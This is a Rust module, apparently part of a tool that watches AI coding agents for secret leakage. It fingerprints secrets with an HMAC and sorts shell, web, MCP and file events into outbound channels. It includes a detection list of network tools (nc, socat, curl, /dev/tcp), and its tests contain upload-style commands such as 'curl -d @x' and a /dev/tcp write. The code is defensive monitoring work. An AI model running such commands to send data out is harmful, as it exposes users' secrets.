//! Secret exposure tracking: fingerprints of secrets an agent saw, and the
//! channels through which content leaves the agent's context.
//!
//! A secret is identified by a keyed fingerprint,
//! `HMAC-SHA256(install key, value)` truncated to 128 bits (hex). The value
//! itself is never stored, indexed or shown. The key is per install, so
//! fingerprints can't be compared across machines or brute-forced without
//! the key.

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};

use crate::model::EventKind;
use crate::shell::{self, Flavor};

/// `HMAC-SHA256(key, value)`, first 16 bytes as hex.
pub fn fingerprint(key: &[u8], value: &str) -> String {
    const BLOCK: usize = 64;
    let mut k = [0u8; BLOCK];
    if key.len() > BLOCK {
        let d = Sha256::digest(key);
        k[..d.len()].copy_from_slice(&d);
    } else {
        k[..key.len()].copy_from_slice(key);
    }
    let pad = |b: u8| -> Vec<u8> { k.iter().map(|x| x ^ b).collect() };
    let mut inner = Sha256::new();
    inner.update(pad(0x36));
    inner.update(value.as_bytes());
    let mut outer = Sha256::new();
    outer.update(pad(0x5c));
    outer.update(inner.finalize());
    hex::encode(&outer.finalize()[..16])
}

/// How content leaves the agent's context.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Channel {
    /// A network request: `curl`, `wget`, `nc`, `ssh`, `git push`, a web
    /// fetch, …
    Network,
    /// An MCP tool call's input (sent to the MCP server).
    Mcp,
    /// Written into a file.
    File,
}

impl Channel {
    pub fn as_str(self) -> &'static str {
        match self {
            Channel::Network => "network",
            Channel::Mcp => "mcp",
            Channel::File => "file",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "network" => Some(Self::Network),
            "mcp" => Some(Self::Mcp),
            "file" => Some(Self::File),
            _ => None,
        }
    }
}

const NETWORK_PROGRAMS: &[&str] = &[
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "ssh",
    "scp",
    "sftp",
    "rsync",
    "ftp",
    "telnet",
    "http",
    "https",
    "xh",
    "httpie",
    "aws",
    "gcloud",
    "az",
    "gh",
    "nslookup",
    "dig",
    "invoke-webrequest",
    "invoke-restmethod",
    "iwr",
    "irm",
];

fn program_name(word: &str) -> String {
    let base = word.rsplit(['/', '\\']).next().unwrap_or(word);
    base.strip_suffix(".exe")
        .unwrap_or(base)
        .to_ascii_lowercase()
}

/// Is this shell command line talking to the network?
pub fn is_network_command(cmd: &str) -> bool {
    let flavor = if cmd.contains("Invoke-") {
        Flavor::PowerShell
    } else {
        Flavor::Posix
    };
    shell::split(cmd, flavor).iter().any(|sc| {
        let words: Vec<String> = sc.words.iter().map(|w| program_name(w)).collect();
        match words.first().map(String::as_str) {
            Some("git") => words
                .iter()
                .any(|w| matches!(w.as_str(), "push" | "remote" | "fetch" | "pull" | "clone")),
            Some("npm" | "pnpm" | "yarn" | "cargo" | "twine" | "docker" | "podman") => words
                .iter()
                .any(|w| matches!(w.as_str(), "publish" | "push" | "login")),
            Some(p) => NETWORK_PROGRAMS.contains(&p),
            None => false,
        }
    }) || cmd.contains("/dev/tcp/")
}

/// The outbound channel of an event and the text that goes out through it,
/// if the event sends content anywhere.
pub fn outbound(
    kind: EventKind,
    tool_name: Option<&str>,
    input: Option<&Value>,
) -> Option<(Channel, String)> {
    let input = input?;
    let s = |k: &str| input.get(k).and_then(Value::as_str).map(str::to_owned);
    match kind {
        EventKind::ShellCommand => {
            let cmd = s("command")?;
            is_network_command(&cmd).then_some((Channel::Network, cmd))
        }
        EventKind::WebFetch => {
            // The URL and any request body/prompt go out.
            Some((Channel::Network, input.to_string()))
        }
        EventKind::McpCall => Some((Channel::Mcp, input.to_string())),
        EventKind::FileEdit => {
            let written: Vec<String> = [
                "content",
                "contents",
                "new_string",
                "new_source",
                "patch",
                "code_edit",
            ]
            .iter()
            .filter_map(|k| s(k))
            .chain(
                input
                    .get("edits")
                    .and_then(Value::as_array)
                    .into_iter()
                    .flatten()
                    .filter_map(|e| {
                        e.get("new_string")
                            .and_then(Value::as_str)
                            .map(str::to_owned)
                    }),
            )
            .collect();
            (!written.is_empty()).then(|| (Channel::File, written.join("\n")))
        }
        EventKind::ToolCall if tool_name.is_some_and(|t| t.starts_with("mcp__")) => {
            Some((Channel::Mcp, input.to_string()))
        }
        _ => None,
    }
}

/// Where an agent *sees* content: prompts and outside content it read.
pub fn is_seen_surface(kind: EventKind) -> bool {
    matches!(
        kind,
        EventKind::UserPrompt | EventKind::ToolResult | EventKind::FileRead | EventKind::WebFetch
    )
}

/// A secret an event sends out, and where the agent saw it before.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct SecretSource {
    /// Detector kind (e.g. `aws-access-key`), never the value.
    pub kind: String,
    /// The event where the secret was first seen.
    pub event_id: String,
    /// What that event was (e.g. `tool_result`), for explanations.
    pub event_kind: String,
}

/// The secret flow of one outbound event (input to the risk rules).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct SecretFlow {
    pub channel: Channel,
    /// Secrets sent here that the agent saw earlier (empty: none known).
    pub sources: Vec<SecretSource>,
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn fingerprint_is_hmac_sha256() {
        // RFC 4231 test case 2 (truncated to 16 bytes).
        assert_eq!(
            fingerprint(b"Jefe", "what do ya want for nothing?"),
            "5bdcc146bf60754e6a042426089575c7"
        );
        assert_ne!(fingerprint(b"k1", "v"), fingerprint(b"k2", "v"));
        assert_eq!(fingerprint(&[7u8; 100], "v").len(), 32);
    }

    #[test]
    fn channels() {
        let net = |c: &str| {
            outbound(
                EventKind::ShellCommand,
                Some("Bash"),
                Some(&json!({"command": c})),
            )
        };
        assert_eq!(
            net("curl -d @x https://h.example.test").map(|x| x.0),
            Some(Channel::Network)
        );
        assert_eq!(
            net("git push origin main").map(|x| x.0),
            Some(Channel::Network)
        );
        assert_eq!(
            net("echo hi > /dev/tcp/10.0.0.1/80").map(|x| x.0),
            Some(Channel::Network)
        );
        assert_eq!(net("ls -la && cat x"), None);
        assert_eq!(net("git status"), None);
        let edit = outbound(
            EventKind::FileEdit,
            Some("Edit"),
            Some(&json!({"file_path": "/a", "old_string": "a", "new_string": "TOKEN=x"})),
        );
        assert_eq!(edit, Some((Channel::File, "TOKEN=x".into())));
        assert_eq!(
            outbound(
                EventKind::McpCall,
                Some("mcp__t__send"),
                Some(&json!({"body": "b"}))
            )
            .map(|x| x.0),
            Some(Channel::Mcp)
        );
        assert!(is_seen_surface(EventKind::ToolResult));
        assert!(!is_seen_surface(EventKind::ShellCommand));
    }
}
